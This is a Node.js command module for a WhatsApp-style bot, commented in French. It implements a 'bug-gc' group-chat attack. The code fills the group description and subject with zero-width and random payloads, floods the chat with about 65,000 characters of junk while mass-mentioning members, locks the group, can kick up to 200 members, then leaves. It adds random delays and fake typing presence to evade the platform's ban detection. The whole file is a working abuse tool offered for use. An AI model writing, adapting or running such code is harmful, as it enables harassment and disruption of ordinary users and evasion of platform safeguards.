'use strict';

const crypto = require('crypto');

/* ============================================================
 * BUG-GC — moteur de payload de groupe
 * ------------------------------------------------------------
 * Cibles : description (512) / sujet (25) / textes 65k / mentions
 * Mention storm sur tous les membres SAUF l'expéditeur
 * Chargement invisible (zero-width) + signature numérique
 * Anti-ban : présence "composing" + jitter aléatoire entre CHAQUE appel
 * ============================================================ */

const LIMITS = {
    SUBJECT: 25,
    DESCRIPTION: 512,
    TEXT: 65_000,     // sous le plafond dur 65 536
    CHUNK: 30_000,
    MENTIONS: 400,
};

const ANTIBAN = { min: 1_500, max: 4_000, leave: 4_000 };

const ZW = '\u200B\u200C\u200D\u2060\uFEFF';
const B64 = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/';
const SIGNATURE = '9'.repeat(16); // 9999999999999999

const sleep = ms => new Promise(r => setTimeout(r, ms));
const antiban = (ms) => sleep(ms ?? (ANTIBAN.min + Math.floor(Math.random() * (ANTIBAN.max - ANTIBAN.min))));
const digits = v => String(v ?? '').replace(/\D/g, '');

function idSet(...vals) {
    const out = new Set();
    for (const v of vals.flat(Infinity)) {
        const d = digits(v);
        if (d) out.add(d);
    }
    return out;
}

function randomFill(len, alphabet = B64) {
    const bytes = crypto.randomBytes(len);
    let out = '';
    for (let i = 0; i < len; i++) out += alphabet[bytes[i] % alphabet.length];
    return out;
}

const invisible = n => ZW.repeat(Math.ceil(n / ZW.length)).slice(0, n);
const numeric = n => randomFill(n, '0123456789');

function buildPayload(mentions) {
    const description = (ZW + SIGNATURE + numeric(LIMITS.DESCRIPTION - ZW.length - SIGNATURE.length))
        .slice(0, LIMITS.DESCRIPTION);

    const subject = (invisible(LIMITS.SUBJECT - 2) + '💀').slice(0, LIMITS.SUBJECT);

    const chunks = [];
    let built = 0;
    while (built < LIMITS.TEXT) {
        const size = Math.min(LIMITS.CHUNK, LIMITS.TEXT - built);
        const body = randomFill(size - 32);
        chunks.push(invisible(8) + SIGNATURE + body + invisible(8));
        built += size;
    }

    return { description, subject, chunks, mentions };
}

module.exports = {
    name: 'bug-gc',
    aliases: ['buggc', 'gcbomb', 'freezegc', 'payloadgc'],
    desc: 'Bug groupe — payload lourd, mention storm, freeze + quit forcé',
    category: 'Bug',
    ownerOnly: true,

    execute: async (...params) => {
        // --- normalisation du contrat execute() ---
        const flat = Object.assign({}, ...params.filter(p => p && typeof p === 'object'));
        const sock = flat.sock || params.find(p => p && typeof p.sendMessage === 'function');
        const m = flat.m || params.find(p => p && p.key && p.message);

        if (!sock) return console.error('[bug-gc] sock introuvable — contrat execute() non respecté');

        const from = flat.from || m?.key?.remoteJid;
        const sender = flat.sender || m?.key?.participant || m?.key?.remoteJid;
        const config = flat.config || {};
        const argv = (flat.args || []).map(a => String(a).toLowerCase());

        const reply = typeof flat.reply === 'function'
            ? flat.reply
            : t => sock.sendMessage(from, { text: t }, { quoted: m });

        if (!from || !from.endsWith('@g.us')) return reply('❌ Uniquement en groupe.');

        // --- permissions ---
        const senderIds = idSet(sender, m?.key?.participant);
        const owners = idSet(config.mainOwner, config.owner, sock.user?.id, sock.user?.lid);
        const isOwner = [...senderIds].some(id => owners.has(id));

        let meta;
        try {
            meta = await sock.groupMetadata(from);
        } catch (e) {
            if (!isOwner) return reply('⚠️ Métadonnées inaccessibles.');
            console.error('[bug-gc] metadata:', e?.message || e);
        }

        const participants = meta?.participants || [];
        const isAdmin = !!m?.isAdmin || participants.some(p =>
            (p.admin === 'admin' || p.admin === 'superadmin') &&
            [...idSet(p.id, p.jid, p.lid, p.phoneNumber)].some(id => senderIds.has(id))
        );

        if (!isAdmin && !isOwner) return reply('⛔️ Réservé aux admins / propriétaire.');

        const selfIsAdmin = participants.some(p =>
            (p.admin === 'admin' || p.admin === 'superadmin') &&
            [...idSet(p.id, p.jid, p.lid)].some(id => owners.has(id))
        );

        // --- cibles : tout le monde sauf l'expéditeur et le bot ---
        const excluded = idSet(sender, sock.user?.id, sock.user?.lid);
        const targets = participants
            .map(p => p.id || p.jid || p.lid)
            .filter(id => id && !excluded.has(digits(id)));

        const mode = argv[0] || 'full';
        const payload = buildPayload(targets.slice(0, LIMITS.MENTIONS));
        const report = [`▸ mode : ${mode}`, `▸ cibles : ${targets.length}`];

        // --- verrou : fermeture du groupe (freeze d'écriture) ---
        if (selfIsAdmin && mode !== 'invisible') {
            try {
                await sock.groupSettingUpdate(from, 'announcement');
                report.push('✅ groupe verrouillé (announcement)');
            } catch (e) { report.push(`❌ verrou : ${e?.message || e}`); }
            await antiban();
        }

        // --- vecteur 1 : description saturée ---
        try {
            await sock.groupUpdateDescription(from, payload.description);
            report.push(`✅ description ${payload.description.length}`);
        } catch (e) { report.push(`❌ description : ${e?.message || e}`); }
        await antiban();

        // --- vecteur 2 : sujet invisible ---
        try {
            await sock.groupUpdateSubject(from, payload.subject);
            report.push('✅ sujet invisible');
        } catch (e) { report.push(`❌ sujet : ${e?.message || e}`); }
        await antiban();

        // --- vecteur 3 : blocs lourds + mention storm ---
        for (let i = 0; i < payload.chunks.length; i++) {
            try {
                await sock.sendPresenceUpdate('composing', from);
                await sock.sendMessage(from, {
                    text: payload.chunks[i],
                    mentions: i === 0 ? payload.mentions : undefined,
                }, { quoted: m });
                report.push(`✅ bloc ${i + 1}/${payload.chunks.length} (${payload.chunks[i].length})`);
            } catch (e) {
                report.push(`❌ bloc ${i + 1} : ${e?.message || e}`);
            }
            await antiban();
        }

        // --- quit forcé : éjection des cibles ---
        if (mode === 'kick' && selfIsAdmin) {
            const batch = targets.slice(0, 200);
            try {
                await sock.groupParticipantsUpdate(from, batch, 'remove');
                report.push(`✅ éjection ${batch.length} membres`);
            } catch (e) { report.push(`❌ éjection : ${e?.message || e}`); }
            await antiban();
        }

        await reply(`🐛 *BUG-GC*\n${report.join('\n')}`);

        // --- quit du bot ---
        if (mode === 'quit' || mode === 'kick') {
            await antiban(ANTIBAN.leave);
            try {
                await sock.groupLeave(from);
            } catch (e) { console.error('[bug-gc] leave:', e?.message || e); }
        }
    },
};
